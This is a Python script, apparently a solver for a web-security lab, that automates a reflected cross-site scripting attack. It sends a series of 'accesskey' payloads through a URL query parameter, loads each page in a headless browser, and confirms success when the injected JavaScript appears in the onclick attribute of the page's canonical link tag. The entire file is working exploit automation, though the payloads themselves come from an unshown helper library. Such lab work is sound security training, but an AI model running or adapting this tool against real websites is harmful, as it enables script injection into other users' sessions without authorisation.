#!/usr/bin/env python3
from urllib.parse import urlparse

from lib.browser import launch
from lib.xss import contexts, driver, source

SELECTOR = "link[rel=canonical]"
_ONCLICK = "(sel) => { const e = document.querySelector(sel); return e && e.getAttribute('onclick'); }"


def solve(args) -> driver.Hit | None:
    host = urlparse(args.url if "//" in args.url else f"//{args.url}").netloc
    with launch(host, session=args.session, headless=not args.headful) as browser:
        for payload in contexts.ACCESSKEY.payloads(args.js):
            url = source.QUERY.url(args.path, args.param, payload)
            browser.page.goto(url, wait_until="load")
            onclick = browser.page.evaluate(_ONCLICK, SELECTOR)
            if onclick and args.js in onclick:
                return driver.Hit("query", "accesskey", payload, url)
    return None


def main() -> None:
    driver.report(solve(driver.arg_parser().parse_args()))


if __name__ == "__main__":
    main()
